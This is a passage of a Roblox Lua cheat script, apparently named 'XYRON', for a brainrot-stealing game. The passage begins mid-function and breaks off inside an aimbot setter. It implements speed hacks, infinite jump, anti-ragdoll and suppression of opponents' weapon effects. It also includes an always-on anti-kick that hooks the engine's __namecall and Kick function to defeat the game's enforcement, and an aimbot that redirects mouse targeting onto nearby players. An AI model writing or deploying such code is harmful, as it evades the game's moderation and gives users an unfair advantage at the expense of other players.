St.modes[k].steal = tonumber(m.steal) or St.modes[k].steal
if type(m.key) == "string" then
pcall(function() St.modes[k].key = Enum.KeyCode[m.key] end)
end
end
end
	end
	if type(data.keys) == "table" then
St.keys = St.keys or {}
for k, name in pairs(data.keys) do
pcall(function() St.keys[k] = Enum.KeyCode[name] end)
end
	end
	if type(data.btnSizes) == "table" then
St.btnSizes = data.btnSizes
for k,v in pairs(St.btnSizes) do
St.btnSizes[k] = math.clamp(tonumber(v) or 50, 20, 200)
end
	end
	if type(data._btnPos) == "table" then St._btnPos = data._btnPos end
	St.stealRadius = tonumber(St.stealRadius) or 60
	St.stealVer = St.stealVer or "V1"
	St.stealBarScale = tonumber(St.stealBarScale) or 1
	if St.showStealBtn == nil then St.showStealBtn = true end
	autoStealRadius = St.stealRadius
	return true
end
loadCfg()
task.spawn(function()
	while true do
task.wait(3)
local ok, err = pcall(saveCfg)
if not ok then warn("[XYRON] autosave 3s fail:", err) end
	end
end)

----------------------------------------------------------------
----------------------------------------------------------------
-- SPEED — full Empire multi-method loop (Velocity / LV / CFrame / ...)
----------------------------------------------------------------
local speedConnection = nil
local currentSpeedValue = 16
St.speedMethod = St.speedMethod or "Velocity"
St.hyperMult = tonumber(St.hyperMult) or 4

local _spd = {
	lastMethod = nil,
	lastMoveDir = Vector3.zero,
	anchoredBySpeed = nil,
	bodyVel = nil, bodyPosition = nil, bodyForce = nil, bodyThrust = nil,
	linearVel = nil, vectorForce = nil, alignPos = nil,
	rocket = nil, rocketTarget = nil,
	attLinVel = nil, attVecForce = nil, attAlign = nil,
	speedTween = nil,
}

local MOVE_KEYS = {
	[Enum.KeyCode.W] = true, [Enum.KeyCode.A] = true, [Enum.KeyCode.S] = true, [Enum.KeyCode.D] = true,
	[Enum.KeyCode.Up] = true, [Enum.KeyCode.Down] = true, [Enum.KeyCode.Left] = true, [Enum.KeyCode.Right] = true,
}

function getCharParts()
	local char = LP.Character
	if not char then return nil, nil end
	local hum = char:FindFirstChildOfClass("Humanoid")
	local root = char:FindFirstChild("HumanoidRootPart")
	if not hum or not root then return nil, nil end
	return hum, root
end


----------------------------------------------------------------
-- SPEED LOOP + INF JUMP — FULL EMPIRE (fetched) — no old leftovers
-- 3 mode (Normal/Lagger/Custom) = St.modes + getActiveMoveSpeed
----------------------------------------------------------------
_spd = _spd or {
	lastMethod = nil,
	lastMoveDir = Vector3.zero,
	anchoredBySpeed = nil,
	bodyVel = nil, bodyPosition = nil, bodyForce = nil, bodyThrust = nil,
	linearVel = nil, vectorForce = nil, alignPos = nil,
	rocket = nil, rocketTarget = nil,
	attLinVel = nil, attVecForce = nil, attAlign = nil,
	speedTween = nil,
}
speedConnection = nil
currentSpeedValue = 16

function isCarryingBrainrot(char)
	if not char then return false end
	local ok, st = pcall(function() return LP:GetAttribute("Stealing") end)
	if ok and st == true then return true end
	local ok2, st2 = pcall(function() return char:GetAttribute("Stealing") end)
	if ok2 and st2 == true then return true end
	for _, v in ipairs(char:GetChildren()) do
if v:IsA("Tool") or v:IsA("Model") or v:IsA("Folder") then
local n = string.lower(tostring(v.Name))
if n:find("brainrot", 1, true) or n:find("carriedbrain", 1, true) then
return true
end
end
	end
	return false
end

function getActiveMoveSpeed()
	-- 3 mode speed: Normal / Lagger / Custom (UI + V2 bar)
	local mode = St.activeMode
	if not mode or not St.modes[mode] then
mode = "Normal"
St.activeMode = "Normal"
	end
	local m = St.modes[mode] or { norm = 59, steal = 30 }
	local norm = math.clamp(tonumber(m.norm) or 59, 1, 200)
	local steal = math.clamp(tonumber(m.steal) or 30, 1, 200)
	if isCarryingBrainrot(LP.Character) then
return steal
	end
	return norm
end

function ensureSpeedAttachment(hrp, key, name)
	local att = _spd[key]
	if not att or att.Parent ~= hrp then
if att then pcall(function() att:Destroy() end) end
att = Instance.new("Attachment")
att.Name = name or "XYRONEmpireSpeedAtt"
att.Parent = hrp
_spd[key] = att
	end
	return att
end

function destroySpeedObjects() if _spd.anchoredBySpeed then pcall(function() _spd.anchoredBySpeed.Anchored = false end); _spd.anchoredBySpeed = nil end if _spd.bodyVel then pcall(function() _spd.bodyVel:Destroy() end); _spd.bodyVel = nil end if _spd.bodyPosition then pcall(function() _spd.bodyPosition:Destroy() end); _spd.bodyPosition = nil end if _spd.bodyForce then pcall(function() _spd.bodyForce:Destroy() end); _spd.bodyForce = nil end if _spd.bodyThrust then pcall(function() _spd.bodyThrust:Destroy() end); _spd.bodyThrust = nil end if _spd.linearVel then pcall(function() _spd.linearVel:Destroy() end); _spd.linearVel = nil end if _spd.vectorForce then pcall(function() _spd.vectorForce:Destroy() end); _spd.vectorForce = nil end if _spd.alignPos then pcall(function() _spd.alignPos:Destroy() end); _spd.alignPos = nil end if _spd.rocket then pcall(function() _spd.rocket:Destroy() end); _spd.rocket = nil end if _spd.rocketTarget then pcall(function() _spd.rocketTarget:Destroy() end); _spd.rocketTarget = nil end if _spd.attLinVel then pcall(function() _spd.attLinVel:Destroy() end); _spd.attLinVel = nil end if _spd.attVecForce then pcall(function() _spd.attVecForce:Destroy() end); _spd.attVecForce = nil end if _spd.attAlign then pcall(function() _spd.attAlign:Destroy() end); _spd.attAlign = nil end if _spd.speedTween then pcall(function() _spd.speedTween:Cancel() end); _spd.speedTween = nil end end function applySpeedMethod(hrp, hum, dir, spd, dt) local step = dt or 1/60 local m = (St.speedMethod or "Velocity") if _spd.lastMethod ~= m then destroySpeedObjects() if m ~= "WalkSpeed" and hum.WalkSpeed ~= 16 then hum.WalkSpeed = 16 end _spd.lastMethod = m end local char = hrp.Parent local targetPos = hrp.Position + (dir * spd * step) local function massImpulse(direction, targetSpeed) local mass = hrp.AssemblyMass or 1 local current = hrp.AssemblyLinearVelocity local desired = Vector3.new(direction.X * targetSpeed, current.Y, direction.Z * targetSpeed) local delta = desired - current pcall(function() hrp:ApplyImpulse(Vector3.new(delta.X, 0, delta.Z) * mass) end) end if m == "Velocity" then massImpulse(dir, spd) elseif m == "AssemblyLinearVelocity" then massImpulse(dir, spd) elseif m == "Velocity Lerp" then local current = hrp.AssemblyLinearVelocity local desired = Vector3.new(dir.X*spd, current.Y, dir.Z*spd) local blended = current:Lerp(desired, 0.6) local mass = hrp.AssemblyMass or 1 pcall(function() hrp:ApplyImpulse(Vector3.new(blended.X - current.X, 0, blended.Z - current.Z) * mass) end) elseif m == "AssemblyLinearVelocity Lerp" then local current = hrp.AssemblyLinearVelocity local desired = Vector3.new(dir.X*spd, current.Y, dir.Z*spd) local blended = current:Lerp(desired, 0.6) local mass = hrp.AssemblyMass or 1 pcall(function() hrp:ApplyImpulse(Vector3.new(blended.X - current.X, 0, blended.Z - current.Z) * mass) end) elseif m == "CFrame" then hrp.CFrame = hrp.CFrame + (dir * spd * step) elseif m == "CFrame Lerp" then hrp.CFrame = hrp.CFrame:Lerp(hrp.CFrame + (dir * spd * step), 0.5) elseif m == "Hyper CFrame" then hrp.CFrame = hrp.CFrame + (dir * spd * ((St.hyperMult or 4) or 4) * step) elseif m == "Anchored CFrame" then if not hrp.Anchored then hrp.Anchored = true _spd.anchoredBySpeed = hrp end hrp.CFrame = hrp.CFrame + (dir * spd * step) elseif m == "PivotTo" then hrp:PivotTo(hrp.CFrame + (dir * spd * step)) elseif m == "Model PivotTo" then if char and char:IsA("Model") then char:PivotTo(char:GetPivot() + (dir * spd * step)) else hrp:PivotTo(hrp.CFrame + (dir * spd * step)) end elseif m == "Tween CFrame" then if _spd.speedTween then pcall(function() _spd.speedTween:Cancel() end) end _spd.speedTween = TS:Create(hrp, TweenInfo.new(step, Enum.EasingStyle.Linear), {CFrame = hrp.CFrame + (dir * spd * step)}) _spd.speedTween:Play() elseif m == "WalkSpeed" then hum.WalkSpeed = spd elseif m == "Humanoid Move" then hum.WalkSpeed = spd hum:Move(dir) elseif m == "Humanoid MoveTo" then hum:MoveTo(targetPos, hrp) elseif m == "BodyVelocity" then if not _spd.bodyVel or _spd.bodyVel.Parent ~= hrp then if _spd.bodyVel then pcall(function() _spd.bodyVel:Destroy() end) end _spd.bodyVel = Instance.new("BodyVelocity") _spd.bodyVel.MaxForce = Vector3.new(math.huge, math.huge, math.huge) _spd.bodyVel.Parent = hrp end _spd.bodyVel.Velocity = Vector3.new(dir.X*spd, _spd.bodyVel.Velocity.Y, dir.Z*spd) elseif m == "BodyPosition" then if not _spd.bodyPosition or _spd.bodyPosition.Parent ~= hrp then if _spd.bodyPosition then pcall(function() _spd.bodyPosition:Destroy() end) end _spd.bodyPosition = Instance.new("BodyPosition") _spd.bodyPosition.MaxForce = Vector3.new(math.huge, math.huge, math.huge) _spd.bodyPosition.P = 500 _spd.bodyPosition.D = 50 _spd.bodyPosition.Parent = hrp end _spd.bodyPosition.Position = targetPos elseif m == "BodyForce" then if not _spd.bodyForce or _spd.bodyForce.Parent ~= hrp then if _spd.bodyForce then pcall(function() _spd.bodyForce:Destroy() end) end _spd.bodyForce = Instance.new("BodyForce") _spd.bodyForce.Parent = hrp end _spd.bodyForce.Force = Vector3.new(dir.X*spd, 0, dir.Z*spd) * 100 elseif m == "BodyThrust" then if not _spd.bodyThrust or _spd.bodyThrust.Parent ~= hrp then if _spd.bodyThrust then pcall(function() _spd.bodyThrust:Destroy() end) end _spd.bodyThrust = Instance.new("BodyThrust") _spd.bodyThrust.Force = Vector3.new(math.huge, math.huge, math.huge) _spd.bodyThrust.Parent = hrp end _spd.bodyThrust.Force = Vector3.new(dir.X*spd, 0, dir.Z*spd) * 100 elseif m == "LinearVelocity" then if not _spd.linearVel or _spd.linearVel.Parent ~= hrp then if _spd.linearVel then pcall(function() _spd.linearVel:Destroy() end) end local att = ensureSpeedAttachment(hrp, "attLinVel", "MoveeLinVelAtt") _spd.linearVel = Instance.new("LinearVelocity") _spd.linearVel.Attachment0 = att _spd.linearVel.MaxForce = 1e8 _spd.linearVel.RelativeTo = Enum.ActuatorRelativeTo.World _spd.linearVel.Parent = hrp end _spd.linearVel.VectorVelocity = Vector3.new(dir.X*spd, _spd.linearVel.VectorVelocity.Y, dir.Z*spd) elseif m == "VectorForce" then if not _spd.vectorForce or _spd.vectorForce.Parent ~= hrp then if _spd.vectorForce then pcall(function() _spd.vectorForce:Destroy() end) end local att = ensureSpeedAttachment(hrp, "attVecForce", "MoveeVecForceAtt") _spd.vectorForce = Instance.new("VectorForce") _spd.vectorForce.Attachment0 = att _spd.vectorForce.RelativeTo = Enum.ActuatorRelativeTo.World _spd.vectorForce.Parent = hrp end _spd.vectorForce.Force = Vector3.new(dir.X*spd, 0, dir.Z*spd) * 100 elseif m == "AlignPosition" then if not _spd.alignPos or _spd.alignPos.Parent ~= hrp then if _spd.alignPos then pcall(function() _spd.alignPos:Destroy() end) end local att = ensureSpeedAttachment(hrp, "attAlign", "MoveeAlignAtt") _spd.alignPos = Instance.new("AlignPosition") _spd.alignPos.Attachment0 = att _spd.alignPos.Mode = Enum.PositionAlignmentMode.OneAttachment _spd.alignPos.MaxForce = math.huge _spd.alignPos.Responsiveness = 15 _spd.alignPos.RigidityEnabled = false _spd.alignPos.Parent = hrp end _spd.alignPos.Position = targetPos elseif m == "ApplyImpulse" then local mass = hrp.AssemblyMass or 1 local current = hrp.AssemblyLinearVelocity local desired = Vector3.new(dir.X * spd, current.Y, dir.Z * spd) local delta = desired - current pcall(function() hrp:ApplyImpulse(Vector3.new(delta.X, 0, delta.Z) * mass) end) elseif m == "RocketPropulsion" then if not _spd.rocket or _spd.rocket.Parent ~= hrp or not _spd.rocketTarget then if _spd.rocket then pcall(function() _spd.rocket:Destroy() end) end if _spd.rocketTarget then pcall(function() _spd.rocketTarget:Destroy() end) end _spd.rocketTarget = Instance.new("Part") _spd.rocketTarget.Name = "MoveeRocketTarget" _spd.rocketTarget.Anchored = true _spd.rocketTarget.CanCollide = false _spd.rocketTarget.Transparency = 1 _spd.rocketTarget.Size = Vector3.new(1,1,1) _spd.rocketTarget.Parent = workspace _spd.rocket = Instance.new("RocketPropulsion") _spd.rocket.MaxThrust = 3000 _spd.rocket.MaxTorque = 1000 _spd.rocket.ThrustP = 100 _spd.rocket.ThrustD = 20 _spd.rocket.TurnP = 100 _spd.rocket.TurnD = 10 _spd.rocket.Target = _spd.rocketTarget _spd.rocket.Parent = hrp end _spd.rocketTarget.Position = targetPos pcall(function() _spd.rocket:Fire() end) end end 

function stopSpeedBoost()
	if speedConnection then
pcall(function() speedConnection:Disconnect() end)
speedConnection = nil
	end
	pcall(destroySpeedObjects)
end

function startSpeedBoost()
	if not St.speedOn then
stopSpeedBoost()
return
	end
	currentSpeedValue = getActiveMoveSpeed()
	if speedConnection then
pcall(function() speedConnection:Disconnect() end)
speedConnection = nil
	end
	-- EMPIRE full loop (RenderStepped)
	speedConnection = RS.RenderStepped:Connect(function(dt)
if not St.speedOn then return end
local char = LP.Character
if not char then return end
local hum = char:FindFirstChildOfClass("Humanoid")
local hrp = char:FindFirstChild("HumanoidRootPart")
if not hum or not hrp then return end
-- ragdoll → stop
local stt = hum:GetState()
if stt == Enum.HumanoidStateType.Physics
or stt == Enum.HumanoidStateType.Ragdoll
or stt == Enum.HumanoidStateType.FallingDown
or hum.Health <= 0 then
_spd.lastMoveDir = Vector3.zero
destroySpeedObjects()
return
end
local md = hum.MoveDirection
local spd = getActiveMoveSpeed()
currentSpeedValue = spd
local dir = Vector3.zero
if md.Magnitude > 0.01 then
_spd.lastMoveDir = md
dir = md
else
-- giữ hướng khi anti ragdoll + phím còn giữ (Empire style)
local anyHeld = false
if type(MOVE_KEYS) == "table" then
for key in pairs(MOVE_KEYS) do
if UIS:IsKeyDown(key) then anyHeld = true break end
end
end
if anyHeld and _spd.lastMoveDir and _spd.lastMoveDir.Magnitude > 0.01 then
dir = _spd.lastMoveDir
end
end
if dir.Magnitude > 0.01 then
applySpeedMethod(hrp, hum, dir.Unit, spd, dt)
else
destroySpeedObjects()
end
	end)
end

function setSpeedOn(on)
	St.speedOn = on and true or false
	if St.speedOn then startSpeedBoost() else stopSpeedBoost() end
	saveCfg()
end

function setActiveMode(mode)
	if not St.modes[mode] then return end
	St.activeMode = mode
	currentSpeedValue = getActiveMoveSpeed()
	if St.speedOn then
startSpeedBoost() -- restart Empire loop
	end
	if _G.XYRONRefreshModeBar then pcall(_G.XYRONRefreshModeBar) end
	if _G.XYRONRefreshV2ModeBar then pcall(_G.XYRONRefreshV2ModeBar) end
	if _G.XYRONRefreshModeCards then pcall(_G.XYRONRefreshModeCards) end
	pcall(saveCfg)
end

----------------------------------------------------------------
-- INFINITE JUMP — FULL EMPIRE (hold + manual 2 mode)
----------------------------------------------------------------
InfJumpState = { enabled = false, mode = "hold", jumpHeld = false }
local _holdInfJumpConn = nil

function stopHoldInfJump()
	if _holdInfJumpConn then
pcall(function() _holdInfJumpConn:Disconnect() end)
_holdInfJumpConn = nil
	end
end

function startHoldInfJump()
	stopHoldInfJump()
	-- FULL Empire hold infinite jump (Velocity)
	_holdInfJumpConn = RS.Heartbeat:Connect(function()
if not InfJumpState.enabled then return end
local char = LP.Character
if not char then return end
local root = char:FindFirstChild("HumanoidRootPart")
local hum = char:FindFirstChildOfClass("Humanoid")
if not root or not hum then return end
local isJumpHeld = UIS:IsKeyDown(Enum.KeyCode.Space) or (hum.Jump == true) or (InfJumpState.jumpHeld == true)
local vel = root.Velocity
pcall(function()
local av = root.AssemblyLinearVelocity
if av then vel = av end
end)
if isJumpHeld and vel.Y < 35 then
local nv = Vector3.new(vel.X, 55, vel.Z)
pcall(function() root.Velocity = nv end)
pcall(function() root.AssemblyLinearVelocity = nv end)
end
if vel.Y < -120 then
local nv = Vector3.new(vel.X, -120, vel.Z)
pcall(function() root.Velocity = nv end)
pcall(function() root.AssemblyLinearVelocity = nv end)
end
	end)
end

function startInfJump()
	InfJumpState.enabled = true
	InfJumpState.mode = St.infJumpMode or "hold"
	startHoldInfJump()
end

function stopInfJump()
	InfJumpState.enabled = false
	InfJumpState.jumpHeld = false
	stopHoldInfJump()
end

function setInfJump(on)
	St.infJump = on and true or false
	if St.infJump then startInfJump() else stopInfJump() end
	saveCfg()
end

function setInfJumpMode(mode)
	-- "hold" | "manual" — Empire dùng cùng loop; manual chỉ pulse jumpHeld
	St.infJumpMode = mode
	InfJumpState.mode = mode
	if St.infJump then startInfJump() end
	saveCfg()
end

-- Mobile JumpButton + Space (Empire)
if not _G._RyxEmpireJumpHook then
	_G._RyxEmpireJumpHook = true
	task.spawn(function()
local pg = LP:WaitForChild("PlayerGui", 15)
if not pg then return end
local function hookJumpButton(btn)
if btn:IsA("GuiButton") and btn.Name == "JumpButton" and not btn:GetAttribute("XYRONInfJumpHooked") then
btn:SetAttribute("XYRONInfJumpHooked", true)
btn.MouseButton1Down:Connect(function()
if InfJumpState.enabled then InfJumpState.jumpHeld = true end
end)
btn.MouseButton1Up:Connect(function()
InfJumpState.jumpHeld = false
end)
end
end
for _, d in ipairs(pg:GetDescendants()) do hookJumpButton(d) end
pg.DescendantAdded:Connect(hookJumpButton)
	end)
	UIS.JumpRequest:Connect(function()
if not InfJumpState.enabled then return end
if InfJumpState.mode == "manual" then
InfJumpState.jumpHeld = true
task.defer(function() InfJumpState.jumpHeld = false end)
end
	end)
	UIS.InputEnded:Connect(function(inp)
if inp.KeyCode == Enum.KeyCode.Space then
InfJumpState.jumpHeld = false
end
	end)
end


-- ANTI KICK (Empire full) — LUÔN BẬT, không bao giờ OFF
----------------------------------------------------------------
local AntiKickState = { enabled = true, brainrotDetected = false, conn = nil }
function enableAntiKick()
	AntiKickState.enabled = true
	St.antiKick = true
	-- namecall Kick shield (executor)
	pcall(function()
if hookmetamethod and not _G._FAGAntiKickHooked then
_G._FAGAntiKickHooked = true
local old
old = hookmetamethod(game, "__namecall", function(self, ...)
local method = (getnamecallmethod and getnamecallmethod()) or ""
if tostring(method) == "Kick" then
if self == LP or (typeof(self) == "Instance" and self:IsA("Player") and self == LP) then
return -- block LocalPlayer:Kick
end
end
return old(self, ...)
end)
end
	end)
	-- block Players.LocalPlayer:Kick via hookfunction if available
	pcall(function()
if hookfunction and not _G._FAGKickFnHooked then
_G._FAGKickFnHooked = true
local oldKick = LP.Kick
if typeof(oldKick) == "function" then
hookfunction(oldKick, function(self, ...)
return -- never kick self
end)
end
end
	end)
	if AntiKickState.conn then return end
	AntiKickState.conn = task.spawn(function()
while true do -- forever
AntiKickState.enabled = true
St.antiKick = true
task.wait(0.5)
local char = LP.Character
local found = false
if char then
for _, tool in ipairs(char:GetChildren()) do
if tool:IsA("Tool") then
local n = tool.Name:lower()
if n:find("brainrot") or n:find("skibidi") or n:find("toilet") then
found = true
break
end
end
end
end
AntiKickState.brainrotDetected = found
end
	end)
end
function disableAntiKick()
	-- KHÔNG BAO GIỜ TẮT — bỏ qua
	enableAntiKick()
end
function setAntiKick(on)
	enableAntiKick()
	saveCfg()
end
task.defer(enableAntiKick)



-- Anti Ragdoll V1=Splatter / V2=No Splatter (full Vynx logic)
AntiRagdollV2 = AntiRagdollV2 or { Connection = nil, Enabled = false, ResetCooldown = 0 }
St.antiRagdollMode = St.antiRagdollMode or "V1" -- V1=Splatter, V2=No Splatter

function forceNoSplatterReset()
	local char = LP.Character
	if not char then return end
	local hum = char:FindFirstChildOfClass("Humanoid")
	local root = char:FindFirstChild("HumanoidRootPart")
	if not hum or not root or hum.Health <= 0 then return end
	pcall(function()
hum:ChangeState(Enum.HumanoidStateType.GettingUp)
root.Velocity = Vector3.zero
root.RotVelocity = Vector3.zero
root.AssemblyLinearVelocity = Vector3.zero
root.AssemblyAngularVelocity = Vector3.zero
for _, obj in ipairs(char:GetDescendants()) do
if obj:IsA("Motor6D") then obj.Enabled = true end
if obj:IsA("Constraint") then obj.Enabled = true end
end
workspace.CurrentCamera.CameraSubject = hum
local PM = LP:FindFirstChild("PlayerScripts") and LP.PlayerScripts:FindFirstChild("PlayerModule")
if PM then
local ok, CM = pcall(function() return require(PM:FindFirstChild("ControlModule")) end)
if ok and CM and CM.Enable then pcall(function() CM:Enable() end) end
end
hum.AutoRotate = true
hum.PlatformStand = false
hum.Sit = false
	end)
end

function startAntiRagdoll()
	stopAntiRagdoll()
	AntiRagdollV2.Enabled = true
	AntiRagdollV2.Connection = RS.Heartbeat:Connect(function()
if not AntiRagdollV2.Enabled or not St.antiRagdoll then return end
local char = LP.Character
if not char then return end
local hum = char:FindFirstChildOfClass("Humanoid")
local root = char:FindFirstChild("HumanoidRootPart")
if not hum or hum.Health <= 0 then return end
local state = hum:GetState()
local ragdolled = (state == Enum.HumanoidStateType.Physics
or state == Enum.HumanoidStateType.Ragdoll
or state == Enum.HumanoidStateType.FallingDown)
local mode = tostring(St.antiRagdollMode or "V1"):upper()
-- V2 = No Splatter (Vynx)
if mode == "V2" or mode == "NO SPLATTER" then
if ragdolled then
local now = tick()
if now - (AntiRagdollV2.ResetCooldown or 0) > 0.15 then
AntiRagdollV2.ResetCooldown = now
forceNoSplatterReset()
end
end
return
end
-- V1 = Splatter (Vynx): clear constraints + Running
if not root then return end
local endTime = LP:GetAttribute("RagdollEndTime")
if endTime and (endTime - workspace:GetServerTimeNow()) > 0 then
ragdolled = true
end
if ragdolled then
pcall(function()
LP:SetAttribute("RagdollEndTime", workspace:GetServerTimeNow())
end)
for _, d in ipairs(char:GetDescendants()) do
if d:IsA("BallSocketConstraint") or
(d:IsA("Attachment") and tostring(d.Name):find("RagdollAttachment")) then
d:Destroy()
end
end
for _, obj in ipairs(char:GetDescendants()) do
if obj:IsA("Motor6D") and obj.Enabled == false then
obj.Enabled = true
end
end
if hum.Health > 0 then
hum:ChangeState(Enum.HumanoidStateType.Running)
end
pcall(function() workspace.CurrentCamera.CameraSubject = hum end)
root.Anchored = false
root.AssemblyLinearVelocity = Vector3.zero
root.AssemblyAngularVelocity = Vector3.zero
end
	end)
end

function stopAntiRagdoll()
	AntiRagdollV2.Enabled = false
	if AntiRagdollV2.Connection then
pcall(function() AntiRagdollV2.Connection:Disconnect() end)
AntiRagdollV2.Connection = nil
	end
	AntiRagdollV2.ResetCooldown = 0
end

function setAntiRagdoll(on)
	St.antiRagdoll = on and true or false
	if St.antiRagdoll then
startAntiRagdoll()
	else
stopAntiRagdoll()
	end
	pcall(saveCfg)
end

function setAntiRagdollMode(mode)
	mode = tostring(mode or "V1"):upper()
	if mode == "V2" or mode == "NO SPLATTER" or mode == "NOSPLATTER" then
St.antiRagdollMode = "V2"
	else
St.antiRagdollMode = "V1"
	end
	if St.antiRagdoll then
stopAntiRagdoll()
startAntiRagdoll()
	end
	pcall(function() if _G.XYRONRefreshAntiRagMode then _G.XYRONRefreshAntiRagMode() end end)
	pcall(saveCfg)
end
_G.XYRONSetAntiRagdollMode = setAntiRagdollMode



----------------------------------------------------------------
-- ANTI GUMMY / BOOGIE / PAINTBALL (XYRON full) — LUÔN BẬT
--------------------------------------------------------------
-- Anti Gummy / Boogie / Bee / Paintball (from Tp Heatseeker)
-- Always ON, no GUI
-- ============================================================
if not _G._FAG_RyxAntiGummyFullLoaded then
	_G._FAG_RyxAntiGummyFullLoaded = true
	task.spawn(function()
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local Lighting = game:GetService("Lighting")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local LocalPlayer = Players.LocalPlayer

local AntiGummy, AntiBoogie, AntiBee = true, true, false -- no Anti Bee
local ANTI_PAINTBALL_ALWAYS_ON = true

local function ResetTool(Char)
if not Char then Char = LocalPlayer.Character end
if not Char then return end
pcall(function()
LocalPlayer:SetAttribute("BlockTools", false)
LocalPlayer:SetAttribute("Web", false)
Char:SetAttribute("BackpackReady", true)
end)
end

local function ClearEffect()
if AntiBee then
for _, V in pairs(Lighting:GetChildren()) do
if V.Name == "BeeBlur" or V.Name == "Flashbang" then
pcall(function() V:Destroy() end)
end
end
local Ctrl = ReplicatedStorage:FindFirstChild("Controllers")
if Ctrl then
local BC = Ctrl:FindFirstChild("BeeLauncherController")
if BC then
local B = BC:FindFirstChild("Buzzing")
if B then pcall(function() B:Stop() end) end
end
end
end
if AntiBoogie then
for _, V in pairs(Lighting:GetChildren()) do
if V.Name == "DiscoEffect" then
pcall(function() V:Destroy() end)
end
end
local Ctrl = ReplicatedStorage:FindFirstChild("Controllers")
if Ctrl then
local BC = Ctrl:FindFirstChild("BoogieBombController")
if BC then
local B = BC:FindFirstChild("BOOM")
if B then pcall(function() B:Stop() end) end
end
end
end
end

local function getMainHudGui()
local pg = LocalPlayer:FindFirstChild("PlayerGui")
return pg and pg:FindFirstChild("Main")
end

local function isPaintballSplatGui(gui)
if not gui or gui.Parent ~= getMainHudGui() then return false end
if not (gui:IsA("ImageLabel") or gui:IsA("ImageButton")) then return false end
if gui:GetAttribute("__UGPaintballIgnore") or gui:GetAttribute("__UGPaintballShrunk") then return false end
return math.abs(gui.Rotation) > 0.01
end

local function shrinkPaintballSplat(gui)
if not gui or gui:GetAttribute("__UGPaintballShrunk") then return end
gui:SetAttribute("__UGPaintballShrunk", true)
gui.Size = UDim2.fromOffset(6, 6)
end

local function runAntiPaintballSweep()
if not ANTI_PAINTBALL_ALWAYS_ON then return end
task.spawn(function()
for _ = 1, 8 do
local main = getMainHudGui()
if not main then break end
for _, c in ipairs(main:GetChildren()) do
if isPaintballSplatGui(c) then
pcall(shrinkPaintballSplat, c)
end
end
task.wait(0.05)
end
end)
end

-- Paintball continuous sweep
task.spawn(function()
while task.wait(0.25) do
if ANTI_PAINTBALL_ALWAYS_ON then
pcall(runAntiPaintballSweep)
end
end
end)

-- Heartbeat: Anti Gummy + Boogie/Bee
RunService.Heartbeat:Connect(function()
if AntiGummy then
pcall(ResetTool)
end
if AntiBoogie or AntiBee then
pcall(ClearEffect)
end
end)

-- Also clear on Lighting child added (instant)
pcall(function()
Lighting.ChildAdded:Connect(function(child)
if not child then return end
local n = child.Name
if AntiBee and (n == "BeeBlur" or n == "Flashbang") then
task.defer(function() pcall(function() child:Destroy() end) end)
end
if AntiBoogie and n == "DiscoEffect" then
task.defer(function() pcall(function() child:Destroy() end) end)
end
end)
end)

-- Paintball: shrink when new splat appears on Main HUD
pcall(function()
local function hookMain(main)
if not main or main:GetAttribute("_RyxAntiPaintballHooked") then return end
main:SetAttribute("_RyxAntiPaintballHooked", true)
main.ChildAdded:Connect(function(c)
task.defer(function()
if isPaintballSplatGui(c) then
pcall(shrinkPaintballSplat, c)
end
end)
end)
end
local pg = LocalPlayer:FindFirstChild("PlayerGui") or LocalPlayer:WaitForChild("PlayerGui", 10)
if pg then
hookMain(pg:FindFirstChild("Main"))
pg.ChildAdded:Connect(function(ch)
if ch.Name == "Main" then
task.defer(function() hookMain(ch) end)
end
end)
end
end)

-- CharacterAdded: ensure tools unblocked
LocalPlayer.CharacterAdded:Connect(function(char)
task.defer(function()
pcall(ResetTool, char)
end)
end)

print("[ryx AllGear] Anti Gummy / Boogie / Bee / Paintball ON (silent)")
	end)
end

-- Setters: luôn ON, không OFF được
function setAntiGummy(on)
	St.antiGummy = true
	AntiFX.gummy = true
	saveCfg()
end
function setAntiBoogie(on)
	St.antiBoogie = true
	AntiFX.boogie = true
	saveCfg()
end
function setAntiPaint(on)
	St.antiPaint = true
	AntiFX.paint = true
	saveCfg()
end

----------------------------------------------------------------
-- TOOL AIMBOT (XYRON full) — LUÔN BẬT
----------------------------------------------------------------
local aimOn = true
local TOOLS = { ["Web Slinger"] = true, ["Paintball Gun"] = true, ["Laser Cape"] = true }
local hooked = {}
local mouseMod, lastAimUp = nil, 0
function getMouse()
	if mouseMod then return mouseMod end
	pcall(function()
local pkg = ReplicatedStorage:FindFirstChild("Packages")
if pkg then mouseMod = require(pkg:WaitForChild("PlayerMouse", 5)) end
	end)
	return mouseMod
end
function bestEnemy()
	local char = LP.Character
	local root = char and char:FindFirstChild("HumanoidRootPart")
	local cam = workspace.CurrentCamera
	if not root or not cam then return nil end
	local best, score = nil, math.huge
	local camPos, camDir = cam.CFrame.Position, cam.CFrame.LookVector
	for _, plr in ipairs(Players:GetPlayers()) do
if plr ~= LP and plr.Character then
local r = plr.Character:FindFirstChild("HumanoidRootPart")
local h = plr.Character:FindFirstChildOfClass("Humanoid")
if r and h and h.Health > 0 then
local d = (r.Position - root.Position).Magnitude
if d <= 100 then
local to = r.Position - camPos
if to.Magnitude > 0.01 then
local ang = math.deg(math.acos(math.clamp(camDir:Dot(to.Unit), -1, 1)))
local sc = d + (ang > 200 and 1000 or 0)
if sc < score then score, best = sc, r end
end
end
end
end
	end
	return best
end
function overrideMouse()
	if not aimOn then return end
	local pm = getMouse()
	if not pm then return end
	local e = bestEnemy()
	if e and e.Parent then
local vel = e.AssemblyLinearVelocity or Vector3.zero
pcall(function()
pm.Hit = CFrame.new(e.Position + vel * 0.1)
pm.Target = e
end)
	end
end
function hookTool(tool)
	if hooked[tool] or not tool then return end
	hooked[tool] = true
	tool.Activated:Connect(overrideMouse)
	tool.Equipped:Connect(function()
task.wait(0.1)
local pm = getMouse()
if pm and aimOn then
local old = pm.Button1Down
pm.Button1Down = function(...)
overrideMouse()
if old then old(...) end
end
end
	end)
end
function watchTools(parent)
	if not parent then return end
	for _, c in ipairs(parent:GetChildren()) do
if TOOLS[c.Name] then hookTool(c) end
	end
	parent.ChildAdded:Connect(function(c)
task.wait(0.05)
if TOOLS[c.Name] then hookTool(c) end
	end)
end
watchTools(LP.Backpack)
if LP.Character then watchTools(LP.Character) end
LP.CharacterAdded:Connect(function(c)
	task.wait(0.2)
	watchTools(c)
	watchTools(LP.Backpack)
end)
RS.RenderStepped:Connect(function()
	if not aimOn then return end
	if tick() - lastAimUp > 0.1 then lastAimUp = tick(); bestEnemy() end
	if UIS:IsMouseButtonPressed(Enum.UserInputType.MouseButton1) then overrideMouse() end
end)
function setToolAim(on)
